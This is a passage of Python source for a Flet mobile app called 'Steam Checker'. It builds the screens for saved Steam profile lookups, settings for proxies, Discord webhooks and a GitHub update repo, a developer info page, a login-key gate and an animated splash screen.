                                                ft.Text(r.get("persona_name") or r.get("steamid64"), size=13, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                                                ft.Text(
                                                    f"{r.get('steamid64')} • Lvl {r.get('level', -1) if r.get('level', -1) >= 0 else 'N/A'} • {r.get('country', 'Not Set')}",
                                                    size=10,
                                                    color=th["text_muted"],
                                                ),
                                            ],
                                            spacing=1,
                                            expand=True,
                                        ),
                                        badge_pill("BANNED" if is_banned else "CLEAN", ok=not is_banned),
                                    ],
                                    spacing=8,
                                ),
                                ft.Text(
                                    f"Games: {r.get('games_count', 0)} (Paid {r.get('paid_count', 0)} / Free {r.get('free_count', 0)}) • "
                                    f"VAC: {r.get('vac_bans', 0)} • Trade: {r.get('trade_ban', 'No')} • {r.get('classification_label', 'Basic')}",
                                    size=11,
                                    color=th["text_secondary"],
                                ),
                                ft.Row(
                                    [
                                        soft_btn("Accountinfo.txt", ICONS.DOWNLOAD, lambda _, rr=r: _export_row(rr), accent=True),
                                        soft_btn("Delete", ICONS.DELETE_OUTLINE, lambda _, sid=r.get("steamid64"): (saved_db.delete_result(sid), render_active_screen(), toast("Removed from saved.")), danger=True, expand=False),
                                    ],
                                    spacing=6,
                                ),
                            ],
                            spacing=6,
                        ),
                        padding=12,
                        radius=16,
                    )
                )

        return ft.Column(
            [
                section_label("SAVED RESULTS (SQLITE v2)", ICONS.BOOKMARK),
                glass_card(
                    ft.Column(
                        [
                            ft.Row(
                                [
                                    soft_btn("All", ICONS.LIST, lambda _: _set_filter("all"), accent=mode == "all"),
                                    soft_btn("Banned", ICONS.GAVEL, lambda _: _set_filter("banned"), accent=mode == "banned"),
                                    soft_btn("Unbanned", ICONS.VERIFIED_USER, lambda _: _set_filter("unbanned"), accent=mode == "unbanned"),
                                ],
                                spacing=6,
                            ),
                            ft.Row(
                                [
                                    ft.Text(f"Showing {len(rows)} saved account(s)", size=11, color=th["text_muted"], expand=True),
                                    soft_btn("Clear All", ICONS.DELETE_SWEEP, lambda _: (saved_db.clear_all(), render_active_screen(), toast("Saved results cleared.")), danger=True, expand=False),
                                ],
                                alignment=ft.MainAxisAlignment.SPACE_BETWEEN,
                            ),
                        ],
                        spacing=8,
                    ),
                    padding=12,
                ),
                *cards,
            ],
            spacing=10,
            scroll=ft.ScrollMode.AUTO,
        )

    def build_settings_screen():
        th = T()
        is_dark = theme_state["name"] == "dark"

        def set_theme(m):
            if theme_state["name"] == m:
                return
            theme_state["name"] = m
            storage_set(STORAGE_KEY_THEME, m)
            apply_theme_global()
            toast(f"Switched to {m.title()} Mode!")

        wh_input = glass_input("Your Discord CV2 Webhook URL", value=webhook_cfg["url"], hint="https://discord.com/api/webhooks/...", password=True, prefix_icon=ICONS.LINK)
        wh_sw = ft.Switch(label="Auto-Send CV2 Webhook Reports", value=app_settings["webhook_enabled"], active_color=th["accent"])
        api_input = glass_input("Optional Steam Web API Key (Faster Checking)", value=steam_api_cfg["key"], hint="Optional • leave blank for keyless mode", password=True, prefix_icon=ICONS.VPN_KEY)

        emoji_fields = {
            k: glass_input(EMOJI_LABELS[k], value=cv2_emojis.get(k, DEFAULT_CV2_EMOJIS[k]), hint="Unicode or <:name:id>")
            for k in DEFAULT_CV2_EMOJIS
        }

        key_input = glass_input("Login Key (4–8 Characters)", hint="Optional app lock key", password=True, prefix_icon=ICONS.LOCK)
        px_input = glass_input("Single Proxy URL (host:port:user:pass or http://...)", value=proxy_cfg["url"], hint="Optional • leave blank for direct", password=True, prefix_icon=ICONS.VPN_LOCK)
        workers_input = glass_input("Workers", value=str(app_settings["workers"]), hint="1-16")
        delay_input = glass_input("Delay (s)", value=str(app_settings["check_delay"]), hint="0.6")
        timeout_input = glass_input("Timeout (s)", value=str(app_settings["timeout"]), hint="20")
        lvl_thresh_input = glass_input("Level Milestone >=", value=str(app_settings["level_threshold"]), hint="10")
        paid_thresh_input = glass_input("Paid Games Milestone >=", value=str(app_settings["paid_threshold"]), hint="10")
        gh_repo_input = glass_input("GitHub Update Repo (owner/repo)", value=app_settings["github_repo"], hint="BabaTotka/Tk-checker", prefix_icon=ICONS.CODE)
        gh_tok_input = glass_input("Optional GitHub Token (For Private Repo Updates)", value=gh_cfg["token"], hint="Leave blank if repo is public", password=True, prefix_icon=ICONS.VPN_KEY)

        def _save_engine(e):
            raw_px = (px_input.value or "").strip()
            proxy_cfg["url"] = normalize_proxy_url(raw_px) if raw_px else ""
            try:
                app_settings["workers"] = max(1, min(20, int((workers_input.value or "4").strip())))
            except ValueError:
                pass
            try:
                app_settings["check_delay"] = max(0.0, float((delay_input.value or "0.6").strip()))
            except ValueError:
                pass
            try:
                app_settings["timeout"] = max(5, min(60, int((timeout_input.value or "20").strip())))
            except ValueError:
                pass
            try:
                app_settings["level_threshold"] = max(1, int((lvl_thresh_input.value or "10").strip()))
            except ValueError:
                pass
            try:
                app_settings["paid_threshold"] = max(1, int((paid_thresh_input.value or "10").strip()))
            except ValueError:
                pass
            app_settings["github_repo"] = (gh_repo_input.value or "").strip() or GITHUB_DEFAULT_REPO
            gh_cfg["token"] = (gh_tok_input.value or "").strip()
            persist_proxy()
            persist_gh_token()
            persist_settings()
            render_active_screen()
            toast("Proxy, engine, milestones & update repo saved!", "#059669")

        def _save_wh(e):
            u = (wh_input.value or "").strip()
            webhook_cfg["url"] = u
            app_settings["webhook_enabled"] = bool(wh_sw.value)
            steam_api_cfg["key"] = (api_input.value or "").strip()
            persist_webhook()
            persist_settings()
            persist_api_key()
            toast("Webhook & API settings saved!", "#059669")

        def _test_wh(e):
            u = (wh_input.value or "").strip()
            if not u.startswith("http"):
                toast("Enter your Discord Webhook URL above first.", "#D97706")
                return
            toast("Sending test CV2 webhook...")
            threading.Thread(
                target=lambda: toast(
                    send_steam_cv2_webhook(
                        u,
                        category="CV2 Webhook Test",
                        account={
                            "working": True,
                            "steamid64": "76561197960287930",
                            "persona_name": "Steam Checker Test",
                            "visibility": "Public",
                            "games_count": 3,
                            "games_names": ["Counter-Strike 2", "Dota 2", "Half-Life 2"],
                            "games_note": "3 games found",
                        },
                        emojis=cv2_emojis,
                    )[1],
                    "#059669",
                ),
                daemon=True,
            ).start()

        def _save_emojis(e):
            for k, f in emoji_fields.items():
                cv2_emojis[k] = (f.value or "").strip() or DEFAULT_CV2_EMOJIS[k]
            persist_emojis()
            toast("CV2 webhook emojis saved!", "#059669")

        def _reset_emojis(e):
            cv2_emojis.clear()
            cv2_emojis.update(DEFAULT_CV2_EMOJIS)
            persist_emojis()
            render_active_screen()
            toast("Emojis reset to defaults.")

        def _set_pin(e):
            ok, res = validate_login_key(key_input.value)
            if not ok:
                toast(res, "#D97706")
                return
            salt = os.urandom(16).hex()
            storage_set(STORAGE_KEY_PIN_SALT, salt)
            storage_set(STORAGE_KEY_PIN_HASH, hash_pin_pbkdf2(res, salt))
            sec_state["pin_enabled"] = True
            sec_state["vault_key"] = derive_vault_key(device_salt, res)
            persist_webhook()
            persist_api_key()
            persist_proxy()
            persist_gh_token()
            key_input.value = ""
            render_active_screen()
            toast("Login key enabled!", "#059669")

        def _disable_pin(e):
            storage_remove(STORAGE_KEY_PIN_SALT)
            storage_remove(STORAGE_KEY_PIN_HASH)
            sec_state["pin_enabled"] = False
            sec_state["vault_key"] = derive_vault_key(device_salt, "")
            persist_webhook()
            persist_api_key()
            persist_proxy()
            persist_gh_token()
            render_active_screen()
            toast("Login key disabled.")

        return ft.Column(
            [
                section_label("APPEARANCE", ICONS.PALETTE),
                glass_card(
                    ft.Row(
                        [
                            soft_btn("Dark Mode", ICONS.DARK_MODE, lambda _: set_theme("dark"), accent=is_dark),
                            soft_btn("Light Mode", ICONS.LIGHT_MODE, lambda _: set_theme("light"), accent=not is_dark),
                        ],
                        spacing=10,
                    ),
                    padding=14,
                ),
                section_label("CV2 WEBHOOK & OPTIONAL API KEY", ICONS.WEBHOOK),
                glass_card(
                    ft.Column(
                        [
                            wh_input,
                            wh_sw,
                            api_input,
                            ft.Row(
                                [
                                    ft.Container(expand=True, content=gradient_btn("Save", ICONS.SAVE, ["#0284C7", "#4F46E5"], _save_wh)),
                                    soft_btn("Test CV2", ICONS.SEND, _test_wh, accent=True),
                                ],
                                spacing=10,
                            ),
                        ],
                        spacing=8,
                    ),
                    padding=15,
                ),
                section_label("CV2 WEBHOOK EMOJI CONFIG", ICONS.EMOJI_EMOTIONS),
                glass_card(
                    ft.Column(
                        [
                            *emoji_fields.values(),
                            ft.Row(
                                [
                                    ft.Container(expand=True, content=gradient_btn("Save Emojis", ICONS.SAVE, ["#0284C7", "#4F46E5"], _save_emojis)),
                                    soft_btn("Reset", ICONS.RESTART_ALT, _reset_emojis),
                                ],
                                spacing=10,
                            ),
                        ],
                        spacing=8,
                    ),
                    padding=15,
                ),
                section_label("PROXY & ENGINE CONFIG", ICONS.ROUTER),
                glass_card(
                    ft.Column(
                        [
                            ft.Row(
                                [
                                    soft_btn("Direct", ICONS.WIFI, lambda _: (app_settings.__setitem__("proxy_mode", "direct"), persist_settings(), render_active_screen()), accent=app_settings["proxy_mode"] == "direct"),
                                    soft_btn("Single", ICONS.VPN_LOCK, lambda _: (app_settings.__setitem__("proxy_mode", "single"), persist_settings(), render_active_screen()), accent=app_settings["proxy_mode"] == "single"),
                                    soft_btn(f"List ({len(proxy_cfg['list'])})", ICONS.LIST, lambda _: (app_settings.__setitem__("proxy_mode", "list"), persist_settings(), render_active_screen()), accent=app_settings["proxy_mode"] == "list"),
                                ],
                                spacing=6,
                            ),
                            px_input,
                            ft.Row(
                                [
                                    ft.Container(expand=True, content=workers_input),
                                    ft.Container(expand=True, content=delay_input),
                                    ft.Container(expand=True, content=timeout_input),
                                ],
                                spacing=6,
                            ),
                            ft.Row(
                                [
                                    ft.Container(expand=True, content=lvl_thresh_input),
                                    ft.Container(expand=True, content=paid_thresh_input),
                                ],
                                spacing=6,
                            ),
                            gh_repo_input,
                            gh_tok_input,
                            ft.Row(
                                [
                                    ft.Container(expand=True, content=gradient_btn("Save Engine", ICONS.SAVE, ["#0284C7", "#4F46E5"], _save_engine)),
                                    soft_btn("Load Proxy .txt", ICONS.UPLOAD_FILE, lambda _: proxy_picker.pick_files(dialog_title="Import proxies.txt", allow_multiple=False, allowed_extensions=["txt"]), accent=True),
                                ],
                                spacing=8,
                            ),
                            ft.Text(
                                "Active Proxy: " + (mask_proxy_url(proxy_cfg["url"]) if app_settings["proxy_mode"] == "single" else (f"{len(proxy_cfg['list'])} proxies loaded" if app_settings["proxy_mode"] == "list" else "Direct (no proxy)")),
                                size=11,
                                color=th["text_muted"],
                            ),
                        ],
                        spacing=8,
                    ),
                    padding=15,
                ),
                section_label("LOGIN KEY & CACHE", ICONS.LOCK),
                glass_card(
                    ft.Column(
                        [
                            key_input,
                            ft.Row(
                                [
                                    ft.Container(expand=True, content=gradient_btn("Set Key", ICONS.LOCK, ["#059669", "#0284C7"], _set_pin)),
                                    soft_btn("Disable", ICONS.LOCK_OPEN, _disable_pin, danger=True),
                                ],
                                spacing=10,
                            ),
                            soft_btn("Clear Lookup Cache", ICONS.CLEANING_SERVICES, lambda _: (_STEAM_CACHE.clear(), toast("Cache cleared!", "#059669"))),
                        ],
                        spacing=8,
                    ),
                    padding=15,
                ),
            ],
            spacing=12,
            scroll=ft.ScrollMode.AUTO,
        )

    def build_info_screen():
        th = T()

        def _run_update_check():
            if update_state["checking"]:
                return
            update_state["checking"] = True
            update_state["msg"] = "Checking GitHub Releases..."
            render_active_screen()

            def _u():
                res = check_apk_update(
                    APP_VERSION,
                    repo_slug=app_settings.get("github_repo", GITHUB_DEFAULT_REPO),
                    github_token=gh_cfg.get("token", ""),
                )
                update_state["checking"] = False
                update_state["msg"] = res.get("msg", "")
                update_state["url"] = res.get("download_url") or res.get("releases_url") or ""
                toast(update_state["msg"], "#059669" if res.get("ok") else "#D97706")
                render_active_screen()

            threading.Thread(target=_u, daemon=True).start()
        dev_card = glass_card(
            ft.Column(
                [
                    ft.Row(
                        [
                            ft.Container(
                                width=54,
                                height=54,
                                border_radius=16,
                                bgcolor="#2EFFFFFF",
                                border=ft.border.all(1.5, "#66FFFFFF"),
                                alignment=ft.alignment.center,
                                content=ft.Icon(ICONS.VERIFIED, color="#FFFFFF", size=26),
                            ),
                            ft.Column(
                                [
                                    ft.Text(OWNER_NAME, size=19, weight=ft.FontWeight.BOLD, color="#FFFFFF"),
                                    ft.Text(f"Lead Developer • {APP_TITLE} v{APP_VERSION}", size=11, color="#E0F2FE"),
                                ],
                                spacing=2,
                                expand=True,
                            ),
                        ],
                        spacing=12,
                    ),
                    ft.Divider(height=1, color="#33FFFFFF"),
                    ft.Row(
                        [
                            ft.Column([ft.Text("DISCORD", size=10, color="#BAE6FD"), ft.Text(OWNER_DISCORD_USER, size=13, color="#FFFFFF", weight=ft.FontWeight.BOLD)], expand=True),
                            ft.Column([ft.Text("DISCORD ID", size=10, color="#BAE6FD"), ft.Text(OWNER_DISCORD_ID, size=12, color="#FFFFFF", weight=ft.FontWeight.BOLD, selectable=True)], expand=True),
                        ]
                    ),
                    ft.Row(
                        [
                            ft.ElevatedButton("Copy User", icon=ICONS.COPY, bgcolor="#FFFFFF", color="#0284C7", expand=True, on_click=lambda _: copy_text(OWNER_DISCORD_USER, "Discord username")),
                            ft.ElevatedButton("Copy ID", icon=ICONS.BADGE, bgcolor="#2EFFFFFF", color="#FFFFFF", expand=True, on_click=lambda _: copy_text(OWNER_DISCORD_ID, "Discord ID")),
                        ],
                        spacing=10,
                    ),
                ],
                spacing=10,
            ),
            gradient=ft.LinearGradient(begin=ft.alignment.top_left, end=ft.alignment.bottom_right, colors=th["credit_grad"]),
            border_color="#4DFFFFFF",
        )

        feat_rows = []
        for idx, (fn, fd) in enumerate(KEY_FEATURES_LIST):
            feat_rows.append(
                ft.Row(
                    [
                        ft.Container(width=6, height=6, border_radius=99, bgcolor=th["accent"], margin=ft.margin.only(top=6)),
                        ft.Column([ft.Text(fn, size=13, weight=ft.FontWeight.BOLD, color=th["text_primary"]), ft.Text(fd, size=11, color=th["text_secondary"])], spacing=1, expand=True),
                    ],
                    vertical_alignment=ft.CrossAxisAlignment.START,
                    spacing=10,
                )
            )
            if idx < len(KEY_FEATURES_LIST) - 1:
                feat_rows.append(ft.Divider(height=1, color=th["divider"]))

        wn_cards = []
        for u in WHATS_NEW_UPDATES:
            hdr = [ft.Text(u["version"], size=12, weight=ft.FontWeight.BOLD, color=th["accent"]), ft.Text(u["date"], size=11, color=th["text_muted"], expand=True)]
            if u.get("is_new"):
                hdr.append(badge_pill("NEW", ok=True))
            wn_cards.append(
                glass_card(
                    ft.Column(
                        [
                            ft.Row(hdr, spacing=8),
                            ft.Text(u["title"], size=14, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                            ft.Text(u["description"], size=12, color=th["text_secondary"]),
                        ],
                        spacing=6,
                    ),
                    padding=14,
                )
            )

        return ft.Column(
            [
                section_label("DEVELOPER INFO", ICONS.CODE),
                dev_card,
                glass_card(
                    ft.Column(
                        [
                            ft.Row([ft.Icon(ICONS.VOLUNTEER_ACTIVISM, color=th["accent"], size=18), ft.Text("Developer Support Notice", size=13, weight=ft.FontWeight.BOLD, color=th["text_primary"])], spacing=8),
                            ft.Text(DEVELOPER_SUPPORT_DISCLOSURE, size=11, color=th["text_secondary"]),
                        ],
                        spacing=6,
                    ),
                    padding=14,
                ),
                section_label("KEY FEATURES", ICONS.AUTO_AWESOME),
                glass_card(ft.Column(feat_rows, spacing=8), padding=14),
                section_label("APK UPDATE SYSTEM", ICONS.SYSTEM_UPDATE),
                glass_card(
                    ft.Column(
                        [
                            ft.Text(f"Installed: v{APP_VERSION} (Build {APP_BUILD_NUMBER}) • com.grimdev.steam_checker", size=11, color=th["text_secondary"]),
                            ft.Text(update_state["msg"] or "Tap Check Updates to query GitHub Releases for newer signed APKs.", size=11, color=th["text_muted"]),
                            ft.Row(
                                [
                                    ft.Container(
                                        expand=True,
                                        content=gradient_btn(
                                            "Check Updates" if not update_state["checking"] else "Checking...",
                                            ICONS.SYSTEM_UPDATE,
                                            ["#0284C7", "#4F46E5"],
                                            lambda _: _run_update_check(),
                                            loading=update_state["checking"],
                                        ),
                                    ),
                                    soft_btn(
                                        "Download APK",
                                        ICONS.DOWNLOAD,
                                        lambda _: page.launch_url(update_state["url"]) if update_state["url"] else toast("Check for updates first.", "#D97706"),
                                        accent=True,
                                        expand=False,
                                        disabled=not bool(update_state["url"]),
                                    ),
                                ],
                                spacing=8,
                            ),
                        ],
                        spacing=8,
                    ),
                    padding=14,
                ),
                section_label("WHAT'S NEW", ICONS.NEW_RELEASES),
                *wn_cards,
            ],
            spacing=12,
            scroll=ft.ScrollMode.AUTO,
        )

    # ===================== AMBIENT ORBS, SHELL, SPLASH & LOGIN GATE =====================
    orb_bg_1 = ft.Container(
        width=230,
        height=230,
        border_radius=999,
        left=-70,
        top=40,
        offset=ft.Offset(0, 0),
        animate_offset=ft.Animation(3200, "easeInOut"),
    )
    orb_bg_2 = ft.Container(
        width=260,
        height=260,
        border_radius=999,
        right=-90,
        bottom=90,
        offset=ft.Offset(0, 0),
        animate_offset=ft.Animation(3600, "easeInOut"),
    )
    orb_bg_3 = ft.Container(
        width=160,
        height=160,
        border_radius=999,
        left=110,
        bottom=260,
        offset=ft.Offset(0, 0),
        animate_offset=ft.Animation(4000, "easeInOut"),
    )

    pulse_dot = ft.Container(
        width=8,
        height=8,
        border_radius=99,
        bgcolor="#10B981",
        scale=1.0,
        animate_scale=ft.Animation(900, "easeInOut"),
    )

    content_switcher = ft.AnimatedSwitcher(
        content=ft.Container(),
        transition=ft.AnimatedSwitcherTransition.FADE,
        duration=240,
        reverse_duration=140,
        switch_in_curve=ft.AnimationCurve.EASE_OUT,
        switch_out_curve=ft.AnimationCurve.EASE_IN,
    )
    top_bar = ft.Container()
    bg_shell = ft.Container(expand=True, animate=ft.Animation(300, "easeOut"))

    def toggle_theme_quick(e=None):
        next_m = "light" if theme_state["name"] == "dark" else "dark"
        theme_state["name"] = next_m
        storage_set(STORAGE_KEY_THEME, next_m)
        apply_theme_global()

    def render_shell_header():
        th = T()
        busy = single_state["busy"] or bulk_state["active"]
        pulse_dot.bgcolor = "#38BDF8" if busy else "#10B981"
        top_bar.bgcolor = th["glass_bg"]
        top_bar.border = ft.border.only(bottom=ft.BorderSide(1, th["glass_border"]))
        top_bar.padding = ft.padding.only(left=14, right=10, top=14, bottom=10)
        top_bar.content = ft.Row(
            [
                ft.Row(
                    [
                        ft.Container(
                            width=36,
                            height=36,
                            border_radius=12,
                            gradient=ft.LinearGradient(colors=["#0EA5E9", "#6366F1"]),
                            border=ft.border.all(1.2, "#66FFFFFF"),
                            alignment=ft.alignment.center,
                            shadow=ft.BoxShadow(blur_radius=14, color="#550EA5E9", offset=ft.Offset(0, 4)),
                            content=ft.Icon(ICONS.SPORTS_ESPORTS, color="#FFFFFF", size=19),
                        ),
                        ft.Column(
                            [
                                ft.Text(APP_TITLE, size=16, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                                ft.Text(APP_SUBTITLE.upper(), size=9, weight=ft.FontWeight.BOLD, color=th["accent"]),
                            ],
                            spacing=0,
                        ),
                    ],
                    spacing=10,
                ),
                ft.Row(
                    [
                        ft.Container(
                            bgcolor=th["accent_soft"],
                            padding=ft.padding.symmetric(horizontal=10, vertical=5),
                            border_radius=999,
                            content=ft.Row(
                                [
                                    pulse_dot,
                                    ft.Text("Busy" if busy else f"v{APP_VERSION}", size=11, weight=ft.FontWeight.BOLD, color=th["accent"]),
                                ],
                                spacing=6,
                                tight=True,
                            ),
                        ),
                        ft.IconButton(
                            icon=ICONS.LIGHT_MODE if theme_state["name"] == "dark" else ICONS.DARK_MODE,
                            icon_color=th["text_primary"],
                            icon_size=20,
                            tooltip="Toggle Theme",
                            on_click=toggle_theme_quick,
                        ),
                    ],
                    spacing=2,
                ),
            ],
            alignment=ft.MainAxisAlignment.SPACE_BETWEEN,
        )

    def render_active_screen():
        builders = [build_check_screen, build_bulk_screen, build_saved_screen, build_settings_screen, build_info_screen]
        content_switcher.content = builders[nav_state["index"]]()
        try:
            page.update()
        except Exception:
            pass

    def switch_tab(idx):
        nav_state["index"] = idx
        nav_bar.selected_index = idx
        render_shell_header()
        render_active_screen()

    nav_bar = ft.NavigationBar(
        selected_index=0,
        on_change=lambda e: switch_tab(e.control.selected_index),
        destinations=[
            ft.NavigationBarDestination(icon=ICONS.SPORTS_ESPORTS, label="Check"),
            ft.NavigationBarDestination(icon=ICONS.LAYERS_OUTLINED, selected_icon=ICONS.LAYERS, label="Bulk"),
            ft.NavigationBarDestination(icon=ICONS.BOOKMARK_BORDER, selected_icon=ICONS.BOOKMARK, label="Saved"),
            ft.NavigationBarDestination(icon=ICONS.SETTINGS_OUTLINED, selected_icon=ICONS.SETTINGS, label="Settings"),
            ft.NavigationBarDestination(icon=ICONS.INFO_OUTLINE, selected_icon=ICONS.INFO, label="Info"),
        ],
    )

    main_layout = ft.SafeArea(
        expand=True,
        top=True,
        bottom=False,
        content=ft.Column([top_bar, ft.Container(content=content_switcher, padding=14, expand=True)], expand=True, spacing=0),
    )

    # ---------- Animated Login Key Gate ----------
    key_gate_input = ft.TextField(label="Enter Login Key (4–8 Chars)", password=True, can_reveal_password=True, border_radius=14, filled=True, text_align=ft.TextAlign.CENTER, width=250)
    key_gate_err = ft.Text("", size=12, color="#EF4444", weight=ft.FontWeight.W_600)
    key_gate_ok = ft.Icon(ICONS.CHECK_CIRCLE, color="#10B981", size=34, visible=False)

    def do_unlock(e=None):
        ok, res = validate_login_key(key_gate_input.value)
        if not ok:
            key_gate_err.value = res
            page.update()
            return
        if hmac.compare_digest(hash_pin_pbkdf2(res, pin_salt_stored), pin_hash_stored):
            sec_state["unlocked"] = True
            sec_state["vault_key"] = derive_vault_key(device_salt, res)
            load_encrypted_data()
            key_gate_err.value = ""
            key_gate_ok.visible = True
            page.update()

            def _fade():
                time.sleep(0.4)
                login_overlay.opacity = 0.0
                page.update()
                time.sleep(0.32)
                login_overlay.visible = False
                key_gate_input.value = ""
                key_gate_ok.visible = False
                render_shell_header()
                render_active_screen()

            threading.Thread(target=_fade, daemon=True).start()
        else:
            key_gate_err.value = "Invalid login key."
            page.update()

    key_gate_input.on_submit = do_unlock
    login_card = ft.Container(
        border_radius=24,
        padding=24,
        width=315,
        animate=ft.Animation(280, "easeOut"),
        content=ft.Column(
            [
                ft.Container(
                    width=64,
                    height=64,
                    border_radius=20,
                    gradient=ft.LinearGradient(colors=["#0284C7", "#4F46E5"]),
                    alignment=ft.alignment.center,
                    shadow=ft.BoxShadow(blur_radius=20, color="#440284C7", offset=ft.Offset(0, 6)),
                    content=ft.Icon(ICONS.LOCK_OUTLINE, color="#FFFFFF", size=30),
                ),
                ft.Text("Steam Checker Access", size=19, weight=ft.FontWeight.BOLD),
                ft.Text("Enter your 4–8 character login key", size=12, color="#94A3B8"),
                key_gate_input,
                key_gate_err,
                key_gate_ok,
                gradient_btn("Verify & Unlock", ICONS.LOCK_OPEN, ["#0284C7", "#4F46E5"], do_unlock),
            ],
            horizontal_alignment=ft.CrossAxisAlignment.CENTER,
            spacing=10,
        ),
    )
    login_overlay = ft.Container(
        expand=True,
        visible=sec_state["pin_enabled"],
        opacity=1.0,
        animate_opacity=ft.Animation(320, "easeOut"),
        alignment=ft.alignment.center,
        content=login_card,
    )

    # ---------- Animated Splash Overlay ----------
    splash_logo = ft.Container(
        width=86,
        height=86,
        border_radius=26,
        gradient=ft.LinearGradient(begin=ft.alignment.top_left, end=ft.alignment.bottom_right, colors=["#0284C7", "#2563EB", "#4F46E5"]),
        alignment=ft.alignment.center,
        shadow=ft.BoxShadow(blur_radius=28, color="#660284C7", offset=ft.Offset(0, 10)),
        scale=0.55,
        animate_scale=ft.Animation(520, "bounceOut"),
        content=ft.Icon(ICONS.SPORTS_ESPORTS, color="#FFFFFF", size=42),
    )
    splash_overlay = ft.Container(
        expand=True,
        alignment=ft.alignment.center,
        opacity=1.0,
        animate_opacity=ft.Animation(380, "easeOut"),
        content=ft.Column(
            [
                splash_logo,
                ft.Text("STEAM CHECKER", size=22, weight=ft.FontWeight.W_900, color="#38BDF8"),
                ft.Text(f"v{APP_VERSION} • Glass Motion • by {OWNER_NAME}", size=11, color="#94A3B8"),
                ft.Container(
                    width=160,
                    margin=ft.margin.only(top=8),
                    content=ft.ProgressBar(color="#38BDF8", bgcolor="#2638BDF8", border_radius=8),
                ),
            ],
            horizontal_alignment=ft.CrossAxisAlignment.CENTER,
            alignment=ft.MainAxisAlignment.CENTER,
            spacing=8,
        ),
    )

    def apply_theme_global():
        th = T()
        page.theme_mode = th["mode"]
        page.bgcolor = th["page_bg"]
        bg_shell.gradient = ft.LinearGradient(begin=ft.alignment.top_left, end=ft.alignment.bottom_right, colors=th["bg_grad"])
        orb_bg_1.bgcolor = th["orb_1"]
        orb_bg_2.bgcolor = th["orb_2"]
        orb_bg_3.bgcolor = th["orb_3"]
        nav_bar.bgcolor = th["nav_bg"]
        nav_bar.indicator_color = th["nav_indicator"]
        login_overlay.gradient = ft.LinearGradient(begin=ft.alignment.top_left, end=ft.alignment.bottom_right, colors=th["bg_grad"])
        login_card.bgcolor = th["glass_bg"]
        login_card.border = ft.border.all(1.2, th["glass_border"])
        login_card.shadow = ft.BoxShadow(blur_radius=24, color=th["shadow"], offset=ft.Offset(0, 10))
        splash_overlay.bgcolor = th["page_bg"]
        render_shell_header()
        render_active_screen()

    bg_shell.content = ft.Stack([orb_bg_1, orb_bg_2, orb_bg_3, main_layout], expand=True)
    page.navigation_bar = nav_bar
    page.add(ft.Stack([bg_shell, login_overlay, splash_overlay], expand=True))
    apply_theme_global()

    # ---------- Background Motion Engine (Splash + Ambient Orbs + Status Pulse) ----------
    def _motion_loop():
        time.sleep(0.08)
        splash_logo.scale = 1.0
        try:
            page.update()
        except Exception:
            return
        time.sleep(0.95)
        splash_overlay.opacity = 0.0
        try:
            page.update()
        except Exception:
            return
        time.sleep(0.4)
        splash_overlay.visible = False
        try:
            page.update()
        except Exception:
            return

        tick = 0
        while True:
            tick += 1
            even = (tick % 2 == 0)
            pulse_dot.scale = 1.35 if even else 0.85
            if tick % 3 == 0:
                flip = ((tick // 3) % 2 == 0)
                orb_bg_1.offset = ft.Offset(0.14 if flip else 0.0, 0.10 if flip else 0.0)
                orb_bg_2.offset = ft.Offset(-0.12 if flip else 0.0, -0.10 if flip else 0.0)
                orb_bg_3.offset = ft.Offset(0.08 if not flip else -0.06, -0.08 if flip else 0.06)
            try:
                page.update()
            except Exception:
                break
            time.sleep(1.0)

    threading.Thread(target=_motion_loop, daemon=True).start()


if __name__ == "__main__":
    ft.app(target=main)
